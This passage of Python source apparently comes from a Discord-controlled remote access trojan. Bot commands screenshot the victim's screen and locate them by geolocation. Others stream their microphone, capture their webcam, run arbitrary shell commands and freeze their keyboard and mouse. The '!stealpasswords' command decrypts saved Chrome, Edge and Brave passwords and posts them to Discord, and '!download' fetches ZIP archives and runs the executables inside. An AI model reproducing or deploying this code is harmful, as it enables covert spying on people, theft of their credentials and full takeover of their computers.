                        description=f"Please provide X and Y coordinates. e.g: ```!whereis <X> <Y>```",
                        color=discord.Colour.red(),
                    )
                    CD.set_footer(text='this is a yotta production!')
                    await message.channel.send(embed=CD)
                    return
                t, u = int(P[1]), int(P[2])
                k = os.path.join(os.path.expanduser("~"), "AppData", "LocalLow", "Microsoft", "Internet Explorer")
                if not os.path.exists(k):
                    os.makedirs(k)
                screenshotPath = os.path.join(k, "current_screen.png")
                with mss.mss() as B5:
                    CE = B5.monitors[1]
                    ss_monitor = B5.grab(CE)
                    whereis_ScreenImage = Image.frombytes("RGB", ss_monitor.size, ss_monitor.bgra, "raw", "BGRX")
                GridSpacing = 100
                CircleRadius = 10
                GridColor = 255, 0, 0
                DrawGrid = ImageDraw.Draw(whereis_ScreenImage)
                whereis_imageW, whereis_imageH = whereis_ScreenImage.size
                for AH in range(0, whereis_imageW, GridSpacing):
                    DrawGrid.line([(AH, 0), (AH, whereis_imageH)], fill=GridColor, width=1)
                    DrawGrid.text((AH + 5, 5), str(AH), fill=GridColor)
                for AI in range(0, whereis_imageH, GridSpacing):
                    DrawGrid.line([(0, AI), (whereis_imageW, AI)], fill=GridColor, width=1)
                    DrawGrid.text((5, AI + 5), str(AI), fill=GridColor)
                DrawGrid.ellipse((t - CircleRadius, u - CircleRadius, t + CircleRadius, u + CircleRadius), fill=GridColor)
                whereis_ScreenImage.save(screenshotPath)
                e = message.guild.get_channel(mediaChannel)
                if e:
                    with open(screenshotPath, "rb") as T:
                        V = await e.send(file=discord.File(T, "screen_with_red_dot.png"))
                    if V and len(V.attachments) > 0:
                        CamAttachment = V.attachments[0].url
                        worldwideEmbed = discord.Embed(
                            title="Whereis Cmd Results",
                            description=f"Red dot placed at coordinates: ({t}, {u})",
                            color=discord.Colour.blue(),
                        )
                        worldwideEmbed.set_footer(text='this is a yotta production!')
                        worldwideEmbed.set_image(url=CamAttachment)
                        await message.channel.send(embed=worldwideEmbed)
                os.remove(screenshotPath)
            except Exception as e:
                CF = discord.Embed(
                    title=f"{ClassicErrorEmoji} Failed",
                    description=f"Error: {str(e)}.",
                    color=discord.Colour.red(),
                )
                CF.set_footer(text='this is a yotta production!')
                await message.channel.send(embed=CF)

        if message.content.strip() in ["!locate", "!loc", "!location", "!pinpoint"] and message.channel.name == cmds_channel.lower():
            async def get_coords():
                pos = await wdg.Geolocator().get_geoposition_async()
                return pos.coordinate.latitude, pos.coordinate.longitude

            def reverse_geocode(lat, lon):
                url = f"https://nominatim.openstreetmap.org/reverse?format=json&lat={lat}&lon={lon}"
                headers = {'User-Agent': 'GeoApp/1.0'}
                return requests.get(url, headers=headers).json().get("display_name", "Address not found")

            async def get_location():
                try:
                    lat, lon = await get_coords()
                    return (
                        f"Precise Coordinates: `{lat}, {lon}` \nAddress: {reverse_geocode(lat, lon)}. \n \n *To get more accurate results, click [here on Google Maps](https://google.com/maps/search/?api=1&query={lat},{lon}). OpenStreetMaps is less accurate.*",
                        True, 
                    )
                except PermissionError:
                    return "ERROR: Enable location access in Windows settings.", False  

            location_result, success = await get_location()

            if success:
                embed_title = f"{ClassicSuccessEmoji} Success - Got Location"
                embed_color = discord.Colour.default()()
            else:
                embed_title = f"{ClassicErrorEmoji} Error - Failed to Get Location"
                embed_color = discord.Colour.red()

            MaamThisIsAWendys = discord.Embed(
                title=embed_title,
                description=location_result,
                color=embed_color,
            )
            MaamThisIsAWendys.set_footer(text='this is a yotta production!')
            await message.channel.send(embed=MaamThisIsAWendys)






        if message.content.strip() in ["!tap", "!join", "!livemic", "!wiretap"] and message.channel.name == cmds_channel.lower():
            guild = message.guild
            voice_channel = guild.get_channel(live_mic_channel.id)
            if isinstance(voice_channel, discord.VoiceChannel):
                try:
                    if guild.voice_client:
                        await guild.voice_client.disconnect()
                    vc = await voice_channel.connect(self_deaf=True)
                    vc.play(PyAudioPCM())
                    CY = discord.Embed(
                        title=f"{ClassicSuccessEmoji} :microphone2: Successfully Tapped into Mic :microphone2:",
                        description=f"I am playing {localUsername}'s mic in <#{live_mic_channel.id}>!",
                        color=discord.Colour.default()(),
                    )
                    CY.set_footer(text='this is a yotta production!')
                    await message.channel.send(embed=CY)
                except Exception as e:
                    EMB_II = discord.Embed(
                        title=f"{ClassicErrorEmoji} Error",
                        description=f"Error: {e}",
                        color=discord.Colour.red(),
                    )
                    EMB_II.set_footer(text='this is a yotta production!')
                    message.channel.send(embed=EMB_II)
            else:
                EMB_I = discord.Embed(
                    title=f"{ClassicErrorEmoji} Error",
                    description=f"An error has occured!",
                    color=discord.Colour.red(),
                )
                EMB_II.set_footer(text='this is a yotta production!')
                message.channel.send(embed=EMB_I)

        if message.content.strip() in ["!camera", "!cam", "!webcam"] and message.channel.name == cmds_channel.lower():
            try:
                screenshotPath = get_webcam()

                if screenshotPath:
                    timeInteger = int(time.time())                
                    day = datetime.fromtimestamp(timeInteger).day
                    if 10 < day < 20:
                        suffix = "th"
                    else:
                        suffix = {1: "st", 2: "nd", 3: "rd"}.get(day % 10, "th")
                    utc_offset_hours = int(time.timezone / -3600) 
                    utc_offset_str = f"UTC{utc_offset_hours:+d}" 
                    cleanTime = datetime.fromtimestamp(timeInteger).strftime(f"%B {day}{suffix}, %Y at %H:%M (Local Time: {utc_offset_str})")
                    e = message.guild.get_channel(mediaChannel)
                    if e:
                        with open(screenshotPath, "rb") as T:
                            filenameTime = datetime.now().strftime("%Y%m%d_%H%M%S")
                            V = await e.send(file=discord.File(T, f"webcam_{filenameTime}.png"))
                        if V and len(V.attachments) > 0:
                            CamAttachment = V.attachments[0].url
                            worldwideEmbed = discord.Embed(
                                title=f"{localUsername}'s Camera",
                                description=f"```Sent at {cleanTime}```",
                                color=discord.Colour.blue(),
                            )
                            worldwideEmbed.set_footer(text='this is a yotta production!')
                            worldwideEmbed.set_image(url=CamAttachment)
                            await message.channel.send(embed=worldwideEmbed)
                        os.remove(screenshotPath)
                else:
                    C9 = discord.Embed(
                        title=f"{ClassicErrorEmoji} Failed",
                        description="No camera found.",
                        color=discord.Colour.red(),
                    )
                    C9.set_footer(text='this is a yotta production!')
                    await message.channel.send(embed=C9)
            except Exception as e:
                errorMovement_II = discord.Embed(
                    title=f"{ClassicErrorEmoji} Failed",
                    description=f"Error capturing image: {str(e)}.",
                    color=discord.Colour.red(),
                )
                errorMovement_II.set_footer(text='this is a yotta production!')
                await message.channel.send(embed=errorMovement_II)


        COMMAND_ALIASES = ["!cmd", "!command", "!demand"]

        if any(message.content.strip().startswith(alias) for alias in COMMAND_ALIASES) and message.channel.name == cmds_channel.lower():
            used_alias = next((alias for alias in COMMAND_ALIASES if message.content.strip().startswith(alias)), None)

            if used_alias:
                r = message.content.strip()[len(used_alias):].strip()
            try:
                s = executeCustomCmd(r, message)
                if s.strip():
                    if len(s) > 1999:
                        cmd_output_file = discord.File(StringIO(s), filename="command_output.txt")
                        CommandTooLong = discord.Embed(
                            title=SuccessMessage,
                            description="Command output is too long. Sending as a file.",
                            color=discord.Colour.default()(),
                        )
                        CommandTooLong.set_footer(text='this is a yotta production!')
                        await message.channel.send(embed=CommandTooLong, file=cmd_output_file)
                    else:
                        cmdEmbed_I = discord.Embed(
                            title=SuccessMessage,
                            description=f"Command output: \n ```{s}```",
                            color=discord.Colour.default()(),
                        )
                        cmdEmbed_I.set_footer(text='this is a yotta production!')
                        await message.channel.send(embed=cmdEmbed_I)
                else:
                    cmdEmbed_II = discord.Embed(
                        title=SuccessMessage,
                        description="Command ran successfully with no output.",
                        color=discord.Colour.default()(),
                    )
                    cmdEmbed_II.set_footer(text='this is a yotta production!')
                    await message.channel.send(embed=cmdEmbed_II)
            except Exception as e:
                errorMovement_II = discord.Embed(
                    title=f"{ClassicErrorEmoji} Failed",
                    description=f"Error while running command on {localUsername}: {str(e)}.",
                    color=discord.Colour.red(),
                )
                errorMovement_II.set_footer(text='this is a yotta production!')
                await message.channel.send(embed=errorMovement_II)
        
        if message.content.strip() in ["!pc", "!stats", "!status", "!pcinfo"] and message.channel.name == cmds_channel.lower():
            platformInfo = platform.uname()
            overall_usage_CPU = psutil.cpu_percent(interval=1)
            this_process = psutil.Process()
            bot_cpu_usage = this_process.cpu_percent(interval=1)
            MemoryInfo = this_process.memory_info()
            virtualMemory = psutil.virtual_memory()
            diskUsage = psutil.disk_usage("/")
            net_stats = psutil.net_io_counters()
            bootTimestamp = datetime.fromtimestamp(psutil.boot_time()).strftime("%Y-%m-%d %H:%M:%S")
            CR = diskUsage.total / 1024**3
            CS, CT = top_five_processes()
            CU = AP(overall_usage_CPU)
            memoryUsage = rate_memory_usage(virtualMemory.percent)
            diskUsage_I = AP(diskUsage.percent)
            CV = AP(bot_cpu_usage)
            smoothBotLatency = round(bot.latency * 1000)
            CW = measure_latency(smoothBotLatency)
            CX = total_space(CR)
            worldwideEmbed = discord.Embed(
                title="System Diagnostics",
                description=f"System Status of **{platformInfo.node}**",
                color=discord.Colour.blue(),
            )
            worldwideEmbed.set_footer(text='this is a yotta production!')
            worldwideEmbed.add_field(
                name="System Info",
                value=f"**OS:** {platformInfo.system} {platformInfo.release}\n**Node Name:** {platformInfo.node}\n**Version:** {platformInfo.version}\n**Processor:** {platformInfo.processor}\n**Boot Time:** {bootTimestamp}",
                inline=False,
            )
            worldwideEmbed.add_field(
                name="CPU",
                value=f"**Cores (Physical/Logical):** {psutil.cpu_count(logical=False)}/{psutil.cpu_count(logical=True)}\n**Overall Usage:** {overall_usage_CPU}% {CU}\n**Bot CPU Usage:** {bot_cpu_usage}% {CV}",
                inline=False,
            )
            worldwideEmbed.add_field(
                name="Memory",
                value=f"**Total:** {virtualMemory.total/1024**3:.2f} GB\n**Used:** {virtualMemory.used/1024**3:.2f} GB ({virtualMemory.percent}%) {memoryUsage}\n**Available:** {virtualMemory.available/1024**3:.2f} GB {memoryUsage}\n**Bot Memory Usage:** {MemoryInfo.rss/1024**3:.2f} GB",
                inline=False,
            )
            worldwideEmbed.add_field(
                name=f"Disk",
                value=f"**Total:** {diskUsage.total/1024**3:.2f} GB {CX}\n**Used:** {diskUsage.used/1024**3:.2f} GB ({diskUsage.percent}%) {diskUsage_I}\n**Free:** {diskUsage.free/1024**3:.2f} GB {diskUsage_I}",
                inline=False,
            )
            worldwideEmbed.add_field(
                name="Network",
                value=f"**Bytes Sent:** {net_stats.bytes_sent/1024**2:.2f} MB\n**Bytes Received:** {net_stats.bytes_recv/1024**2:.2f} MB \n**Ping:** {smoothBotLatency}ms {CW}",
                inline=False,
            )
            BH = "\n".join([f"Name: **{A["name"]}**, CPU%: **{A["cpu_percent"]}**" for A in CS])
            worldwideEmbed.add_field(
                name="Top 5 Processes by CPU Usage", value=BH if BH else "No data available", inline=False
            )
            BI = "\n".join(
                [
                    f"Name: **{A["name"]}**, Memory: **{A["memory_info"].rss/1024**2:.2f} MB**"
                    for A in CT
                ]
            )
            worldwideEmbed.add_field(
                name="Top 5 Processes by Memory Usage", value=BI if BI else "No data available", inline=False
            )
            await message.channel.send(embed=worldwideEmbed)
        
        if message.content.startswith("!listprocs") and message.channel.name == cmds_channel.lower():
            await list_processes_function(message)

        if message.content.startswith("!freeze") and message.channel.name == cmds_channel.lower():
            global keyboard_listener, mouse_listener, input_blocked

            if not input_blocked:
                keyboard_listener = keyboard.Listener(on_press=on_press, suppress=True)
                mouse_listener = mouse.Listener(on_click=on_click, suppress=True)

                keyboard_listener.start()
                mouse_listener.start()
                input_blocked = True

                freezeEmbed = discord.Embed(
                    title=f"{ClassicSuccessEmoji} Successfully Froze Keyboard!",
                    description=f"I have frozen {localUsername}'s keyboard!",
                    color=discord.Colour.default()(),
                )
                freezeEmbed.set_footer(text='this is a yotta production!')
                await message.channel.send(embed=freezeEmbed)
            else:
                freezeEmbedfail = discord.Embed(
                    title=f"{ClassicErrorEmoji} Error - Keyboard Already Frozen",
                    description=f"I have already frozen {localUsername}'s keyboard.",
                    color=discord.Colour.red(),
                )
                freezeEmbedfail.set_footer(text='this is a yotta production!')
                await message.channel.send(embed=freezeEmbedfail)

        if message.content.startswith("!unfreeze") and message.channel.name == cmds_channel.lower():
            if input_blocked:
                if keyboard_listener is not None:
                    keyboard_listener.stop()
                    keyboard_listener = None 

                if mouse_listener is not None:
                    mouse_listener.stop()
                    mouse_listener = None 

                input_blocked = False

                unfreezeEmbed = discord.Embed(
                    title=f"{ClassicSuccessEmoji} Successfully Unfroze Keyboard!",
                    description=f"I have unfrozen {localUsername}'s keyboard!",
                    color=discord.Colour.default()(),
                )
                unfreezeEmbed.set_footer(text='this is a yotta production!')
                await message.channel.send(embed=unfreezeEmbed)
            else:
                unfreezeEmbedFail = discord.Embed(
                    title=f"{ClassicErrorEmoji} Error - Keyboard Already Unfrozen",
                    description=f"{localUsername}'s keyboard is already unfrozen. If you want to freeze the keyboard again, run `!freeze`.",
                    color=discord.Colour.red(),
                )
                unfreezeEmbedFail.set_footer(text='this is a yotta production!')
                await message.channel.send(embed=unfreezeEmbedFail)







        if message.content.strip() in ["!password", "!passwords", "!stealpasswords", "!grabpasswords", "!pass", "!grabpass"] and message.channel.name == cmds_channel.lower():
            try:
                async def fetch_passwords():
                    def decrypt_password(encrypted_password, decryption_key):
                        try:
                            nonce, ciphertext, auth_tag = encrypted_password[3:15], encrypted_password[15:-16], encrypted_password[-16:]
                            aes_cipher = AES.new(decryption_key, AES.MODE_GCM, nonce=nonce)
                            decrypted_password = aes_cipher.decrypt_and_verify(ciphertext, auth_tag)
                            return decrypted_password.decode("utf-8")
                        except Exception as error:
                            return f"Decryption failed: {error}"

                    def get_encryption_key(browser_name):
                        local_state_paths = {
                            "Chrome": "Google\\Chrome\\User Data\\Local State",
                            "Edge": "Microsoft\\Edge\\User Data\\Local State",
                            "Brave": "BraveSoftware\\Brave-Browser\\User Data\\Local State",
                        }
                        try:
                            local_state_file = os.path.join(os.getenv("LOCALAPPDATA"), local_state_paths.get(browser_name, ""))
                            with open(local_state_file, "r") as file:
                                local_state_data = json.load(file)
                            encrypted_key = base64.b64decode(local_state_data["os_crypt"]["encrypted_key"])[5:]
                            decryption_key = win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
                            return decryption_key
                        except Exception:
                            return None

                    async def extract_login_data(database_path, browser_name):
                        if not os.path.exists(database_path):
                            return
                        try:
                            temp_db_path = "C:\\Users\\Public\\TempLoginData"
                            copyfile(database_path, temp_db_path)
                            connection = sqlite3.connect(temp_db_path)
                            cursor = connection.cursor()
                            cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
                            encryption_key = get_encryption_key(browser_name)
                            if not encryption_key:
                                return
                            
                            embed = discord.Embed(title=f"{browser_name} Password Info", color=discord.Colour.blue())
                            embed.set_footer(text='this is a yotta production!')
                            total_characters, field_count, batch_number = 0, 0, 1
                            
                            for url, username, encrypted_password in cursor.fetchall():
                                decrypted_password = decrypt_password(encrypted_password, encryption_key)
                                username_display = username if username else "No username"
                                password_info = (
                                    f":page_facing_up: Website: {url}\n"
                                    f":bust_in_silhouette: Username: {username_display}\n"
                                    f":key: Password: {decrypted_password}"
                                )
                                
                                if total_characters + len(password_info) > 6000 or field_count == 25:
                                    await message.channel.send(embed=embed)
                                    batch_number += 1
                                    embed = discord.Embed(
                                        title=f"{browser_name} Password Info (Batch {batch_number})",
                                        color=discord.Colour.blue(),
                                    )
                                    embed.set_footer(text='this is a yotta production!')
                                    total_characters, field_count = 0, 0
                                
                                embed.add_field(name=f"Password {field_count + 1}", value=password_info, inline=False)
                                total_characters += len(password_info)
                                field_count += 1
                            
                            if field_count > 0:
                                await message.channel.send(embed=embed)
                            
                            connection.close()
                            os.remove(temp_db_path)
                        except Exception as error:
                            error_embed = discord.Embed(
                                title=f"{ClassicErrorEmoji} Failed",
                                description=f"Error while retrieving passwords for {browser_name}: {error}",
                                color=discord.Colour.red(),
                            )
                            error_embed.set_footer(text='this is a yotta production!')
                            await message.channel.send(embed=error_embed)

                    browser_paths = {
                        "Chrome": os.path.join(
                            os.getenv("LOCALAPPDATA"),
                            "Google\\Chrome\\User Data\\Default\\Login Data",
                        ),
                        "Edge": os.path.join(
                            os.getenv("LOCALAPPDATA"),
                            "Microsoft\\Edge\\User Data\\Default\\Login Data",
                        ),
                        "Brave": os.path.join(
                            os.getenv("LOCALAPPDATA"),
                            "BraveSoftware\\Brave-Browser\\User Data\\Default\\Login Data",
                        ),
                    }

                    for browser_name, db_path in browser_paths.items():
                        await extract_login_data(db_path, browser_name)

                await fetch_passwords()
            except Exception as error:
                error_embed = discord.Embed(
                    title=f"{ClassicErrorEmoji} Failed",
                    description=f"Unexpected error: {error}",
                    color=discord.Colour.red(),
                )
                error_embed.set_footer(text='this is a yotta production!')
                await message.channel.send(embed=error_embed)

        if message.content.startswith("!close") and message.channel.name == cmds_channel.lower():
            process_keyword = message.content[len("!close "):].strip().lower()
            if not process_keyword:
                embed=discord.Embed(
                    title=f"{ClassicErrorEmoji} Missing Arguments", description=f"Please specify a process to close! (e.g: `!close chrome`, `close roblox`)", color=discord.Colour.red()
                )
                embed.set_footer(text='this is a yotta production!')
                await message.channel.send(embed=embed)
                return
            closed_count = 0
            for proc in psutil.process_iter(['name']):
                try:
                    if process_keyword in proc.info['name'].lower():
                        
                        proc.kill()
                        closed_count += 1
                except (psutil.AccessDenied, psutil.NoSuchProcess):
                    embed=discord.Embed(title=f"{ClassicSuccessEmoji} Successfully Closed Process", description=f"Closed {closed_count} instances containing {process_keyword}!", color=discord.Colour.default()())
                    embed.set_footer(text='this is a yotta production!')
                    await message.channel.send(embed=embed)

            if closed_count > 0:
                embed=discord.Embed(title=f"{ClassicSuccessEmoji} Successfully Closed Process", description=f"Closed {closed_count} instances containing {process_keyword}!", color=discord.Colour.default()())
                embed.set_footer(text='this is a yotta production!')
                await message.channel.send(embed=embed)
            else:
                embed=discord.Embed(title=f"{ClassicErrorEmoji} Failed", description=f"There were no processes containing {process_keyword}.", color=discord.Colour.red())
                embed.set_footer(text='this is a yotta production!')
                await message.channel.send(embed=embed)

        if message.content.strip().split()[0] in ["!dl", "!download"] and message.channel.name == cmds_channel.lower():
            try:
                args = message.content.split(" ", 2)
                if len(args) < 3:
                    embed=discord.Embed(title="Invalid Command", description="Usage: `!download <URL> <Directory>`", color=discord.Colour.red())
                    embed.set_footer(text='this is a yotta production!')
                    await message.channel.send(embed=embed)
                    return
                url = args[1]
                target_dir = args[2]
                embed=discord.Embed(title=f"{ClassicSuccessEmoji} Starting Process", description=f"Downloading from `{url}`...", color=discord.Colour.default()())
                embed.set_footer(text='this is a yotta production!')
                await message.channel.send(embed=embed)
                response = requests.get(url)
                if response.status_code == 200:
                    filename = os.path.join(target_dir, url.split("/")[-1])
                    os.makedirs(target_dir, exist_ok=True)
                    with open(filename, 'wb') as file:
                        for chunk in response.iter_content(chunk_size=1024):
                            if chunk:
                                file.write(chunk)
                    embed=discord.Embed(title=f"{ClassicSuccessEmoji} Download Complete", description=f"File `{filename}` downloaded successfully.", color=discord.Colour.default()())
                    embed.set_footer(text='this is a yotta production!')
                    await message.channel.send(embed=embed)

                    if zipfile.is_zipfile(filename):
                        extract_dir = os.path.join(target_dir, "extracted_files")
                        os.makedirs(extract_dir, exist_ok=True)
                        with zipfile.ZipFile(filename, 'r') as zip_ref:
                            zip_ref.extractall(extract_dir)
                        os.remove(filename)
                        for root, dirs, files in os.walk(extract_dir):
                            for file in files:
                                file_path = os.path.join(root, file)
                                file_type, _ = mimetypes.guess_type(file_path)

                                if file.endswith(('.exe', '.scr')):
                                    embed=discord.Embed(title=f"{ClassicSuccessEmoji} Executing File", description=f"Running executable: `{file_path}`", color=discord.Colour.default()())
                                    embed.set_footer(text='this is a yotta production!')
                                    await message.channel.send(embed=embed)
                                    subprocess.Popen(file_path, shell=True)

                                if file.endswith('.jar'):
                                    try:
                                        subprocess.run(['java', '-version'], stdout=subprocess.PIPE, stderr=subprocess.PIPE, check=True)
                                        embed=discord.Embed(title=f"{ClassicSuccessEmoji} Executing JAR File", description=f"Running JAR file: `{file_path}`", color=discord.Colour.default()())
                                        embed.set_footer(text='this is a yotta production!')
                                        await message.channel.send(embed=embed)
                                        subprocess.Popen(['java', '-jar', file_path])
                                    except FileNotFoundError:
                                        embed=discord.Embed(title=f"{ClassicErrorEmoji} Java Not Found", description=f"Java is not installed. Cannot run JAR file: `{file_path}`", color=0xFF0000)
                                        embed.set_footer(text='this is a yotta production!')
                                        await message.channel.send(embed=embed)
                    else:
                        embed=discord.Embed(title=f"{ClassicErrorEmoji} Not a ZIP File", description=f"The file `{filename}` is not a ZIP file.", color=discord.Colour.red())
                        embed.set_footer(text='this is a yotta production!')
                        await message.channel.send(embed=embed)
                else:
                    embed=discord.Embed(title=f"{ClassicErrorEmoji} Download Failed", description=f"HTTP Status Code: {response.status_code}", color=discord.Colour.red())
                    embed.set_footer(text='this is a yotta production!')
                    await message.channel.send(embed=embed)
            except Exception as e:
                embed=discord.Embed(title=f"{ClassicErrorEmoji} Error Occurred", description=f"An error occurred: `{str(e)}`", color=discord.Colour.red())
                embed.set_footer(text='this is a yotta production!')
                await message.channel.send(embed=embed)
        
        if message.content.strip() in ["!toggle audio", "!audio", "!toggleaudio"] and message.channel.name == cmds_channel.lower():
            global audio_enabled
            audio_enabled = not audio_enabled  
            status = "enabled" if audio_enabled else "disabled"
            embed=discord.Embed(title=f"{ClassicSuccessEmoji} Toggled Audio Recording Successfully", description=f"The continuous audio recording is now {status}.", color=discord.Colour.default()())
            embed.set_footer(text='this is a yotta production!')
            await message.channel.send(embed=embed)
        
        if message.content.strip() in ["!shutdown", "!sd", "!suicide"] and message.channel.name == cmds_channel.lower():
            guild = message.guild
            role = guild.get_role(AdminRoleID)

            if not role:
                embed=discord.Embed(
                    title="Error",
                    description="Role not found. Check the role ID.",
                    color=discord.Colour.red(),
                )
                embed.set_footer(text='this is a yotta production!')
                await message.channel.send(
                    embed=embed
                )
                return

            embed = discord.Embed(
                title=f"Shutdown Confirmation",
                description=f"React with {ClassicSuccessEmoji} to confirm shutdown. A person with the specified role is required.",
                color=discord.Colour.red(),
            )
            embed.set_footer(text='this is a yotta production!')

            message = await message.channel.send(embed=embed)
            await message.add_reaction(f"{ClassicSuccessEmoji}")

            def check(reaction, user):
                member = guild.get_member(user.id)
                return (
                    reaction.message.id == message.id
                    and str(reaction.emoji) == f"{ClassicSuccessEmoji}"
                    and role in member.roles
                )

            try:
                reaction, user = await bot.wait_for("reaction_add", timeout=45.0, check=check)
                embed=discord.Embed(
                    title="Shutdown Success",
                    description="Shutdown confirmed.",
                    color=discord.Colour.default()(),
                )
                embed.set_footer(text='this is a yotta production!')
                await message.channel.send(
                    embed=embed
                )
                exit(0)
            except asyncio.TimeoutError:
                embed=discord.Embed(
                    title="Shutdown Failed",
                    description="No valid reactions received. Shutdown cancelled.",
                    color=discord.Colour.red(),
                )
                embed.set_footer(text='this is a yotta production!')
                await message.channel.send(
                    embed=embed
                )


bot.run(bot_token)